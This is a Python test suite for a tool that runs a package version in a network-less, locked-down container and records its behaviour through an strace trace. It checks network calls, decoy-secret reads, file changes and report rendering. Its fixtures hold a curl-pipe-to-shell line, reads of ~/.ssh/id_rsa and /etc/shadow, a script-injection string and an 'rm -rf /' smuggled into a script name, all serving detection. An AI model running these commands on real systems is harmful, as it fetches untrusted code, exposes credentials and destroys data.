"""Runtime scanners run the pinned version in a locked-down container and record what it does."""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import textwrap
import unittest
from pathlib import Path
from unittest import mock

from portal import core, qa_config, runtime, runtime_page, runtime_worker as worker
from tests import test_qa
from tests.test_qa import Repo, empty

TRACE = textwrap.dedent(r'''
    10 execve("/usr/bin/env", ["env", "-i", "HOME=/home/user", "pip"], 0x7ffe /* 3 vars */) = 0
    10 execve("/usr/local/bin/pip", ["pip", "install", "."], 0x7ffe /* 3 vars */) = 0
    10 execve("/nope/sh", ["sh", "-c", "curl x"], 0x1 /* 3 vars */) = -1 ENOENT (No such file or directory)
    10 execve("/bin/sh", ["sh", "-c", "curl http://203.0.113.9/x | sh"], 0x1 /* 3 vars */) = 0
    11 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.5")}, 16) = -1 ENETUNREACH (Network is unreachable)
    11 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.5")}, 16) = -1 ENETUNREACH (Network is unreachable)
    11 connect(4, {sa_family=AF_INET6, sin6_port=htons(8080), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "2001:db8::1", &sin6_addr), sin6_scope_id=0}, 28) = -1 ENETUNREACH (Network is unreachable)
    11 connect(4, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT (No such file or directory)
    11 connect(4, {sa_family=AF_UNIX, sun_path="/run/user/0/bus"}, 110) = -1 ENOENT (No such file or directory)
    11 connect(5, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0
    11 sendto(5, "\366\242\1\0\0\1\0\0\0\0\0\0\ttelemetry\7example\7invalid\0\0\34\0\1", 43, MSG_NOSIGNAL, NULL, 0) = 43
    11 sendto(6, "GET /not-a-dns-question HTTP/1.1\r\nHost: x\r\n\r\n", 43, MSG_NOSIGNAL, NULL, 0) = 43
    11 bind(7, {sa_family=AF_INET, sin_port=htons(8000), sin_addr=inet_addr("0.0.0.0")}, 16) = 0
    12 openat(AT_FDCWD, "/home/user/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3
    12 openat(AT_FDCWD, "/home/user/.config/app/settings.ini", O_RDONLY) = -1 ENOENT (No such file or directory)
    12 openat(AT_FDCWD, "/usr/lib/python3.12/os.py", O_RDONLY|O_CLOEXEC) = 3
    12 openat(AT_FDCWD, "/tmp/pip-req-build-a1b2c3d4/out.txt", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 4
    12 openat(AT_FDCWD, "/work/src/build/lib.txt", O_WRONLY|O_CREAT, 0666) = 4
    12 openat(AT_FDCWD, "relative.txt", O_WRONLY|O_CREAT, 0666) = 4
    12 openat(AT_FDCWD, "/usr/bin/evil", O_WRONLY|O_CREAT, 0755) = -1 EROFS (Read-only file system)
    12 unlink("/home/user/.bashrc") = -1 ENOENT (No such file or directory)
    12 openat(AT_FDCWD, "/dev/null", O_WRONLY) = 3
    12 openat(AT_FDCWD, "/tmp/hw2qd5_1", O_WRONLY|O_CREAT|O_EXCL, 0600) = 5
    12 unlink("/tmp/hw2qd5_1") = 0
    12 openat(AT_FDCWD, "/tmp/password", O_WRONLY|O_CREAT, 0600) = 5
    13 openat(AT_FDCWD, "/etc/shadow", O_RDONLY <unfinished ...>
    12 mkdir("/tmp/<script>alert(1)</script>", 0777) = 0
    13 <... openat resumed>) = -1 EACCES (Permission denied)
    12 --- SIGCHLD {si_signo=SIGCHLD} ---
    12 +++ exited with 0 +++
''')


def root_with_strace():
    if os.geteuid() != 0 or not shutil.which('strace') or not shutil.which('unshare'):
        return False
    try:
        return subprocess.run(['unshare', '-n', 'strace', '-o', os.devnull, 'true'], capture_output=True, timeout=20).returncode == 0
    except (OSError, subprocess.SubprocessError):
        return False


class Trace(unittest.TestCase):
    def setUp(self):
        self.seen, self.inside = worker.parse(TRACE)

    def rows(self, kind):
        return sorted(self.seen[kind].values(), key=lambda r: json.dumps(r, sort_keys=True))

    def test_programs_started_exclude_the_wrapper_the_planned_command_and_failed_tries(self):
        self.assertEqual(self.rows('processes'),
                         [dict(program='/bin/sh', command='sh -c curl http://203.0.113.9/x | sh', times=1)])

    def test_connections_lookups_and_listening(self):
        net = self.rows('network')
        self.assertIn(dict(kind='internet address', address='203.0.113.5', port=443, result='ENETUNREACH', times=2), net)
        self.assertIn(dict(kind='internet address', address='[2001:db8::1]', port=8080, result='ENETUNREACH', times=1), net)
        self.assertIn(dict(kind='local socket', address='/run/user/0/bus', port=None, result='ENOENT', times=1), net)
        # Control: the name service cache socket every program tries is not an observation.
        self.assertFalse(any('nscd' in str(r['address']) for r in net))
        # The looked-up name is read from the question itself. A lookalike payload is not a name.
        self.assertEqual(self.rows('lookups'), [dict(name='telemetry.example.invalid', times=1)])
        self.assertEqual(self.rows('listening'), [dict(address='0.0.0.0', port=8000, result='ok', times=1)])

    def test_files_decoys_and_home(self):
        self.assertEqual(self.rows('secrets'), [dict(path='~/.ssh/id_rsa', action='read', result='ok', times=1)])
        reads = {(r['path'], r['result']) for r in self.rows('reads')}
        # A call split by another process is joined. Ordinary library reads are not listed.
        self.assertEqual(reads, {('~/.config/app/settings.ini', 'ENOENT'), ('/etc/shadow', 'EACCES')})
        changes = {(r['path'], r['action'], r['result']) for r in self.rows('changes')}
        # A randomly named temporary file is counted. Lookalike: an eight-letter name that is a word is listed.
        self.assertEqual(changes, {('/usr/bin/evil', 'write', 'EROFS'), ('/tmp/password', 'write', 'ok'),
                                   ('~/.bashrc', 'delete', 'ENOENT'), ('/tmp/<script>alert(1)</script>', 'create folder', 'ok')})
        # Changes inside the project folder, the install folder and pip's temporary build folder are counted, not listed.
        self.assertEqual(self.inside, 5)

    def test_name_lookup_without_a_captured_name_is_still_reported(self):
        seen, _ = worker.parse('1 connect(5, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("10.0.0.1")}, 16) = -1 ENETUNREACH (x)\n', skip=0)
        self.assertEqual(list(seen['lookups'].values()), [dict(name=None, times=1)])

    def test_strings_and_questions(self):
        self.assertEqual(worker.unescape(r'a\tb\x41\101\"\\'), b'a\tbAA"\\')
        question = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03org\x00\x00\x01\x00\x01'
        self.assertEqual(worker.lookup_name(question), 'example.org')
        self.assertIsNone(worker.lookup_name(question[:2] + b'\x81' + question[3:]))      # an answer, not a question
        self.assertIsNone(worker.lookup_name(b'GET / HTTP/1.1\r\nHost: example.org\r\n\r\n'))
        self.assertIsNone(worker.lookup_name(question[:12] + b'\x07exa mpl\x03org\x00\x00\x01\x00\x01'))

    def test_control_removes_only_identical_actions(self):
        control, _ = worker.parse('1 unlink("/home/user/.bashrc") = -1 ENOENT (x)\n'
                                  '1 openat(AT_FDCWD, "/usr/bin/other", O_WRONLY|O_CREAT, 0755) = -1 EROFS (x)\n', skip=0)
        removed = worker.subtract(self.seen, control)
        self.assertEqual(removed, 1)
        self.assertNotIn(('~/.bashrc', 'delete', 'ENOENT'), self.seen['changes'])
        self.assertIn(('/usr/bin/evil', 'write', 'EROFS'), self.seen['changes'])


@unittest.skipUnless(root_with_strace(), 'needs root, strace and unshare')
class Live(unittest.TestCase):
    """The recorder on a real process with the network cut off, as the unprivileged user."""
    def test_a_probe_program_is_observed_and_the_trace_is_out_of_its_reach(self):
        with tempfile.TemporaryDirectory(prefix='se-live-') as tmp:
            os.chmod(tmp, 0o755)
            work, home, logs = (os.path.join(tmp, n) for n in ('work', 'home', 'log'))
            for folder, mode in ((work, 0o1777), (home, 0o1777), (logs, 0o700)):
                os.mkdir(folder)
                os.chmod(folder, mode)
            probe = textwrap.dedent('''
                import os, socket, subprocess
                try:
                    s = socket.socket(); s.settimeout(1); s.connect(('203.0.113.5', 443))
                except OSError:
                    pass
                subprocess.run(['id'], stdout=subprocess.DEVNULL)
                open('/tmp/se-runtime-probe', 'w').write('x')
                open('inside.txt', 'w').write('x')
                for name in ('.ssh/id_rsa', '.config/app/settings.ini'):
                    try:
                        open(os.path.expanduser('~/' + name)).read()
                    except OSError:
                        pass
                try:
                    open(%r + '/launch-0.txt', 'w').write('erased')
                except OSError:
                    pass
            ''') % logs
            self.assertTrue(worker.as_user('nobody', lambda: worker.write_files(work + '/src', {'app.py': probe})))
            self.assertTrue(worker.as_user('nobody', lambda: worker.write_files(home, worker.DECOYS)))
            python = shutil.which('python3')
            step = dict(name='launch', seconds=60, commands=[[python, '-I', 'app.py']],
                        control=dict(files={}, commands=[[python, '-I', '-c', 'pass']]))
            try:
                row = worker.run_step(step, (work, home, logs), dict(HOME=home, PATH='/usr/bin:/bin'),
                                      user='nobody', prefix=('unshare', '-n'))
            finally:
                if os.path.exists('/tmp/se-runtime-probe'):
                    os.unlink('/tmp/se-runtime-probe')
            seen = row['observations']
            self.assertEqual(row['commands'], [dict(command=[python, '-I', 'app.py'], exit=0, timed_out=False, output=None)])
            self.assertEqual([(r['address'], r['port'], r['result']) for r in seen['network']], [('203.0.113.5', 443, 'ENETUNREACH')])
            self.assertTrue(any(r['program'].endswith('/id') for r in seen['processes']))
            self.assertIn(('/tmp/se-runtime-probe', 'write', 'ok'), {(r['path'], r['action'], r['result']) for r in seen['changes']})
            self.assertEqual([(r['path'], r['result']) for r in seen['secrets']], [('~/.ssh/id_rsa', 'ok')])
            self.assertIn(('~/.config/app/settings.ini', 'ENOENT'), {(r['path'], r['result']) for r in seen['reads']})
            self.assertGreaterEqual(row['inside_changes'], 1)
            # The observed program could not reach the recording.
            self.assertTrue(any(r['path'].endswith('/launch-0.txt') and r['result'] == 'EACCES' for r in seen['changes']))

    def test_a_program_that_never_ends_is_stopped(self):
        with tempfile.TemporaryDirectory(prefix='se-live-') as tmp:
            os.chmod(tmp, 0o755)
            work, home, logs = (os.path.join(tmp, n) for n in ('work', 'home', 'log'))
            for folder, mode in ((work, 0o1777), (home, 0o1777), (logs, 0o700)):
                os.mkdir(folder)
                os.chmod(folder, mode)
            worker.as_user('nobody', lambda: worker.write_files(work + '/src', {}))
            row = worker.run_step(dict(name='launch', seconds=2, commands=[['sleep', '60']]), (work, home, logs),
                                  dict(HOME=home, PATH='/usr/bin:/bin'), user='nobody', prefix=('unshare', '-n'))
            self.assertEqual(row['commands'], [dict(command=['sleep', '60'], exit=None, timed_out=True, output=None)])
            # A command that ends with an error keeps its last printed lines, as plain text and bounded.
            noisy = 'import sys; print("x" * 100000); sys.stderr.write("\\x1b[31mModuleNotFoundError\\x1b[0m: no gi\\n"); sys.exit(3)'
            row = worker.run_step(dict(name='launch', seconds=30, commands=[[shutil.which('python3'), '-I', '-c', noisy]]),
                                  (work, home, logs), dict(HOME=home, PATH='/usr/bin:/bin'), user='nobody', prefix=('unshare', '-n'))
            said = row['commands'][0]['output']
            self.assertEqual(row['commands'][0]['exit'], 3)
            self.assertTrue(said.endswith('ModuleNotFoundError: no gi'))
            self.assertLessEqual(len(said), worker.OUTPUT)
            self.assertNotIn('\x1b', said)


class Plan(unittest.TestCase):
    """The plan is made from Git objects read as data. Nothing in the project picks the container."""
    def repo(self, files):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        for name, text in files.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text)
        for argv in ('init -q', 'add .', '-c user.email=a@example.org -c user.name=Test commit -qm init'):
            subprocess.run(['git', *argv.split()], cwd=root, check=True)
        commit = subprocess.run(['git', 'rev-parse', 'HEAD'], cwd=root, check=True, stdout=subprocess.PIPE).stdout.decode().strip()
        return root, commit

    def test_python_project(self):
        root, commit = self.repo({'pyproject.toml': textwrap.dedent('''
            [project]
            name = "demo"
            version = "1"
            dependencies = ["requests>=2", "click", "evil @ https://example.invalid/evil.whl", "x; python_version < '3'"]
            [project.scripts]
            zeta = "demo:main"
            alpha = "demo:main"
            "bad name; rm -rf /" = "demo:main"
        '''), 'requirements.txt': '--index-url https://example.invalid/simple\n-r other.txt\nrich==13.7.0  # pinned\n'})
        steps, rows, deps = runtime.plan(root, commit)
        self.assertEqual(rows, [])
        self.assertEqual([s['name'] for s in steps], ['install', 'launch'])
        self.assertEqual(steps[0]['commands'], [runtime.PIP])
        self.assertIn('--no-index', runtime.PIP)
        self.assertEqual(steps[0]['control']['commands'], [runtime.PIP])
        self.assertEqual(steps[1]['commands'], [['/work/prefix/bin/alpha']])
        self.assertEqual(steps[1]['origin'], 'the first command the project declares (alpha)')
        # The command named like the project wins over the first one, and a window program wins over both.
        named = 'name = "Zeta_Tool"\n[project.scripts]\nalpha = "a:b"\nzeta-tool = "a:b"\n'
        root2, commit2 = self.repo({'pyproject.toml': '[project]\n' + named})
        self.assertEqual(runtime.plan(root2, commit2)[0][1]['commands'], [['/work/prefix/bin/zeta-tool']])
        root3, commit3 = self.repo({'pyproject.toml': '[project]\n' + named + '[project.gui-scripts]\nwindow = "a:b"\n'})
        self.assertEqual(runtime.plan(root3, commit3)[0][1]['commands'], [['/work/prefix/bin/window']])
        # Only plain names and versions are fetched. A URL, a marker and pip options are skipped and counted.
        self.assertEqual(deps, dict(wanted=['requests>=2', 'click', 'rich==13.7.0'], skipped=4, screen=False))
        self.assertEqual(runtime.plan(root, commit, runtime.Settings(prefetch=False))[2], dict(wanted=[], skipped=0, screen=False))
        self.assertIn('uv-build', runtime.BACKENDS)

    def test_a_window_program_gets_a_pretend_screen(self):
        files = {'pyproject.toml': '[project]\nname = "app"\nversion = "1"\ndependencies = ["PyGObject>=3.42", "pycairo", "psutil"]\n'
                                   '[project.scripts]\napp = "app:main"\n'}
        root, commit = self.repo(files)
        steps, rows, deps = runtime.plan(root, commit)
        # The toolkits come with the desktop part of the image and are not fetched. The control is an empty window.
        self.assertEqual(deps, dict(wanted=['psutil'], skipped=0, screen=True))
        self.assertEqual(steps[1]['control']['commands'], [['python3', 'se_control.py']])
        self.assertIn('Gtk.Application', steps[1]['control']['files']['se_control.py'])
        # The operator can switch it off or on, and it is never on without a launch.
        self.assertFalse(runtime.plan(root, commit, runtime.Settings(screen=False))[2]['screen'])
        self.assertFalse(runtime.plan(root, commit, runtime.Settings(use=('install', )))[2]['screen'])
        # Lookalike: a project that only mentions a toolkit in its name or a comment is not a window program.
        plain = {'pyproject.toml': '[project]\nname = "pyqt6-stubs-helper"\nversion = "1"\ndependencies = ["click"]  # not PyQt6\n'
                                   '[project.scripts]\napp = "app:main"\n'}
        root2, commit2 = self.repo(plain)
        self.assertFalse(runtime.plan(root2, commit2)[2]['screen'])
        self.assertTrue(runtime.plan(root2, commit2, runtime.Settings(screen=True))[2]['screen'])
        desk = runtime.recipe(['psutil'], True)
        self.assertIn('xvfb', desk)
        self.assertIn('gir1.2-gtk-4.0', desk)
        self.assertNotIn('xvfb', runtime.recipe(['psutil']))
        self.assertEqual(runtime.settings(dict(screen=True)).screen, True)
        with self.assertRaises(ValueError):
            runtime.settings(dict(screen='auto'))

    def test_node_project_runs_only_its_install_scripts(self):
        root, commit = self.repo({'package.json': json.dumps(dict(
            name='demo', scripts=dict(postinstall='node setup.js', test='jest', start='node server.js'),
            bin=dict(demo='./cli.js'))), 'cli.js': '#!/usr/bin/env node\n'})
        steps, rows, deps = runtime.plan(root, commit)
        self.assertEqual(steps[0]['commands'], [['npm', 'run', 'postinstall']])
        self.assertEqual(steps[1]['commands'], [['node', './cli.js']])
        self.assertEqual(deps['wanted'], [])
        # Lookalike: a bin path that leaves the project is not run; the start script is the fallback.
        root, commit = self.repo({'package.json': json.dumps(dict(name='demo', bin='../../bin/sh', scripts=dict(start='node s.js')))})
        steps, rows, _ = runtime.plan(root, commit)
        self.assertEqual([r['name'] for r in rows], ['install'])
        self.assertEqual(steps[0]['commands'], [['npm', 'run', 'start']])

    def test_declared_program_is_started_with_the_interpreter_it_names(self):
        def launch(files):
            root, commit = self.repo(files)
            steps, rows, _ = runtime.plan(root, commit, runtime.Settings(use=('launch', )))
            return steps[0]['commands'][0] if steps else None
        package = json.dumps(dict(name='demo', bin=dict(demo='bin/demo')))
        self.assertEqual(launch({'package.json': package, 'bin/demo': '#!/usr/bin/env bash\necho hi\n'}), ['bash', 'bin/demo'])
        self.assertEqual(launch({'package.json': package, 'bin/demo': '#!/usr/bin/env node\n'}), ['node', 'bin/demo'])
        self.assertEqual(launch({'package.json': package, 'bin/demo': '#!/bin/sh\n'}), ['sh', 'bin/demo'])
        # Lookalikes: an interpreter outside the fixed list, a file with no first line to go by, a missing file.
        self.assertIsNone(launch({'package.json': package, 'bin/demo': '#!/usr/bin/perl -w\n'}))
        self.assertIsNone(launch({'package.json': package, 'bin/demo': 'echo no shebang\n'}))
        self.assertIsNone(launch({'package.json': package}))
        self.assertEqual(launch({'package.json': json.dumps(dict(name='demo', bin='./cli.js')), 'cli.js': '// js\n'}), ['node', './cli.js'])

    def test_nothing_to_run_off_and_operator_command(self):
        root, commit = self.repo({'README.md': 'text\n', 'pyproject.toml': 'not toml [[['})
        steps, rows, _ = runtime.plan(root, commit, runtime.Settings(use=('launch', )))
        self.assertEqual([(r['name'], r['state'], r['enabled']) for r in rows],
                         [('install', 'off', False), ('launch', 'nothing_to_run', True)])
        self.assertEqual(steps, [])
        steps, rows, _ = runtime.plan(root, commit, runtime.Settings(use=('launch', ), launch=('python3', '-m', 'demo')))
        self.assertEqual(steps[0]['commands'], [['python3', '-m', 'demo']])
        self.assertNotIn('control', steps[0])

    def test_settings(self):
        self.assertEqual(runtime.settings({}), runtime.Settings())
        chosen = runtime.settings(dict(use=['launch'], engine='podman', launch=['demo', '--version'], launch_seconds=5))
        self.assertEqual((chosen.use, chosen.engine, chosen.launch, chosen.launch_seconds), (('launch', ), 'podman', ('demo', '--version'), 5))
        for bad in (dict(use=['deploy']), dict(engine='sudo'), dict(launch='rm -rf /'), dict(launch_seconds=0),
                    dict(network='open'), dict(prefetch='yes')):
            with self.assertRaises(ValueError):
                runtime.settings(bad)
        config = qa_config.parse(dict(runtime_scanners=dict(use=[])))
        self.assertEqual(config.runtime.use, ())
        self.assertEqual(qa_config.Config().runtime, runtime.Settings())

    def test_container_is_locked_down_by_the_tool(self):
        argv = runtime.command('docker', 'sha256:' + 'a' * 64, '{}', '/tmp/x/resolv.conf')
        for flag in ('--network=none', '--read-only', '--cap-drop=ALL', '--security-opt=no-new-privileges', '--pull=never', '--rm'):
            self.assertIn(flag, argv)
        # No host folder, device, extra network or privilege reaches the container. The one shared
        # file is the resolver setting the tool wrote, read-only.
        self.assertEqual([argv[i + 1] for i, a in enumerate(argv) if a == '-v'], ['/tmp/x/resolv.conf:/etc/resolv.conf:ro'])
        self.assertFalse(any(a.startswith(('--volume', '--mount', '--privileged', '--device', '--net=', '--network=host', '--pid=', '--ipc='))
                             for a in argv))
        self.assertIn('--only-binary=:all:', runtime.recipe(['click']))
        self.assertNotIn('--only-binary', runtime.recipe())
        with mock.patch('shutil.which', return_value=None):
            with self.assertRaisesRegex(ValueError, 'need Docker or Podman'):
                runtime.engine()


def observed(req, **changes):
    """A runtime report as the worker would return it, for one version."""
    seen = {kind: [] for kind in runtime.KINDS}
    seen['network'] = [dict(kind='internet address', address='203.0.113.5', port=443, result='ENETUNREACH', times=2)]
    seen['secrets'] = [dict(path='~/.ssh/id_rsa', action='read', result='ok', times=1)]
    seen['changes'] = [dict(path='/tmp/<script>alert(1)</script>', action='write', result='ok', times=1)]
    ran = dict(name='install', enabled=True, state='ran', reason=None, origin=None,
               commands=[dict(command=runtime.PIP, exit=1, timed_out=False,
                              output='ModuleNotFoundError: No module named <b>gi</b>')], seconds=3.2, observations=seen, more={},
               inside_changes=4, control=True, control_removed=7, trace_cut=False)
    report = dict(schema=runtime.SCHEMA, repo=req['repo'], tag=req['tag'], commit=req['commit'],
                  request_sha256=req['request_sha256'], tool=None, observed_at='2027-01-01T00:00:00+00:00', network='blocked',
                  engine=dict(name='docker', version='Docker version 27'),
                  image=dict(base=runtime.BASE_IMAGE, id='sha256:' + 'b' * 64, recipe_sha256='c' * 64, desktop=False,
                             prefetched=['click'], prefetch_failed=['<i>odd</i>'], prefetch_skipped=2),
                  decoys=['~/.ssh/id_rsa'], lookup_names=True, screen=False, limits=[*runtime.LIMITS, runtime.NO_SCREEN],
                  scanners=[ran, dict(name='launch', enabled=False, state='off', reason='Switched off for this run.')])
    report.update(changes)
    return report


class Report(unittest.TestCase):
    setUp, cli, check = Repo.setUp, Repo.cli, Repo.check

    def test_report_binds_to_one_version_and_rejects_malformed_input(self):
        good = observed(self.req)
        self.assertIs(runtime.bind(good, self.req), good)
        with self.assertRaisesRegex(ValueError, 'different version'):
            runtime.bind(observed(self.req, commit='f' * 40), self.req)
        for bad in (observed(self.req, network='open'), observed(self.req, schema='other'),
                    observed(self.req, scanners=good['scanners'][:1]), observed(self.req, engine=None)):
            with self.assertRaises(ValueError):
                runtime.validate(bad)
        self.assertEqual(runtime.brief(good)[0]['observations']['network'], 1)
        self.assertEqual(runtime.brief(good)[1], dict(name='launch', enabled=False, state='off'))

    def test_page_shows_runtime_observations_as_observations(self):
        from portal import qa_page
        from portal.qa_brief import brief
        report = self.check(empty(self.req))
        plain = qa_page.render(report, {})
        self.assertIn('Runtime scanners', plain)
        self.assertIn('The program was not run for this review', plain)
        self.assertNotIn('id="runtime"', plain)
        report['runtime'] = runtime.bind(observed(self.req), self.req)
        page = qa_page.render(report, {})
        self.assertIn('What it printed before it stopped', page)
        # The hint about a missing part appears only when the printed lines name one.
        self.assertIn('They name a part that is not in the container', page)
        other = observed(self.req)
        other['scanners'][0]['commands'][0]['output'] = 'Error: no downloaded versions yet'
        self.assertNotIn('They name a part that is not in the container', runtime_page.section(other))
        self.assertIn('1 could not be: &lt;i&gt;odd&lt;/i&gt;', page)
        self.assertIn('No screen was provided', page)
        self.assertIn('No module named &lt;b&gt;gi&lt;/b&gt;', page)
        self.assertNotIn('<b>gi</b>', page)
        for text in ('What it did when it was run', 'Runtime scanner · install', '203.0.113.5', 'Planted decoy secrets it opened',
                     'The command ended with an error', 'What this does not show', 'Observed on one run'):
            self.assertIn(text, page)
        # Text from the observed program stays inert.
        self.assertNotIn('<script>alert(1)</script>', page)
        self.assertIn('&lt;script&gt;alert(1)&lt;/script&gt;', page)
        self.assertEqual(brief(report)['runtime_scanners'], runtime.brief(report['runtime']))

    def test_run_assembles_a_valid_report_from_the_container_reply(self):
        seen = {kind: [] for kind in runtime.KINDS}
        reply = dict(steps=[dict(name='launch', commands=[dict(command=['demo'], exit=None, timed_out=True, output=None)], seconds=20.0,
                                 observations=seen, more={}, inside_changes=0, control_removed=0, control=False, trace_cut=False)],
                     lookup_names=True, decoys=['~/.netrc'], strace=True)
        calls = []

        real = subprocess.run

        def fake(argv, **options):
            if argv[0] != 'docker':
                return real(argv, **options)
            calls.append((argv, options))
            if argv[1] == '--version':
                return mock.Mock(stdout=b'Docker version 27.0\n')
            return mock.Mock(returncode=0, stdout=json.dumps(reply).encode(), stderr=b'')
        with mock.patch.object(runtime, 'build', return_value='sha256:' + 'd' * 64) as build, \
                mock.patch.object(runtime, 'engine', return_value='docker'), mock.patch('subprocess.run', side_effect=fake):
            report = runtime.run(self.req, self.git, runtime.Settings(use=('launch', ), launch=('demo', )))
        build.assert_called_once_with('docker', [], False)
        argv, options = calls[0]
        self.assertEqual(argv[:2], ['docker', 'run'])
        self.assertIn('--network=none', argv)
        # The pinned version goes in as an archive of the commit. No folder of this computer is shared.
        self.assertTrue(options['input'].startswith(b'pax_global_header') or b'entry.py' in options['input'][:4096])
        self.assertEqual([(r['name'], r['state']) for r in report['scanners']], [('install', 'off'), ('launch', 'ran')])
        self.assertEqual(report['commit'], self.req['commit'])
        self.assertEqual(report['scanners'][1]['origin'], 'chosen by the operator')
        runtime.bind(json.loads(core.encode(report)), self.req)

    def test_audit_says_runtime_observations_were_not_repeated(self):
        from portal import qa_audit
        published = self.check(empty(self.req))
        published['runtime'] = observed(self.req)
        result = qa_audit.audit(published, self.git)
        self.assertEqual(result['differences'], 0)
        self.assertIn('The published review shows what the program did when it was run',
                      [r['what'] for r in result['findings'] if r['level'] == 'cannot_check'])


class Site(unittest.TestCase):
    """A runtime report from the job that ran project code is untrusted input to the published section."""
    setUp, cli, check = Repo.setUp, Repo.cli, Repo.check
    found, release, section = test_qa.ReviewSite.found, test_qa.ReviewSite.release, test_qa.ReviewSite.section

    def test_a_bound_report_is_shown_and_any_other_is_left_out(self):
        from portal import qa_site
        self.section()
        clones = {'outside/demo': self.git}
        plain = qa_site.assemble(clones, self.store)
        entry = core.decode(plain['catalog.json'])['reviews'][0]
        self.assertIsNone(entry['runtime_scanners'])
        self.assertIn('Runtime scanners: not run.', plain['index.html'].decode())
        good = observed(self.req)
        site = qa_site.assemble(clones, self.store, runtime=dict(demo=good))
        entry = core.decode(site['catalog.json'])['reviews'][0]
        self.assertEqual([(r['name'], r['state']) for r in entry['runtime_scanners']], [('install', 'ran'), ('launch', 'off')])
        self.assertIn('Runtime scanners: install ran · launch switched off.', site['index.html'].decode())
        self.assertIn('What it did when it was run', site['demo/index.html'].decode())
        self.assertNotIn(b'<script>alert(1)</script>', site['demo/index.html'])
        qa_site.publish({}, site, self.store)
        # Lookalikes: a report of another version, a malformed one and one for an unselected slug are not shown.
        for bad in (dict(demo=observed(self.req, commit='f' * 40)), dict(demo=dict(schema=runtime.SCHEMA)),
                    dict(demo='text'), dict(other=good)):
            self.assertEqual(qa_site.assemble(clones, self.store, runtime=bad)['demo/report.json'], plain['demo/report.json'])
        # A published report whose runtime part was swapped for another version is refused.
        report = core.decode(site['demo/report.json'])
        report['runtime'] = observed(self.req, commit='f' * 40)
        forged = dict(site, **{'demo/report.json': core.encode(report)})
        forged['SHA256SUMS'] = core.inventory(forged)
        with self.assertRaises(ValueError):
            qa_site.publish({}, forged, self.store)


if __name__ == '__main__':
    unittest.main()
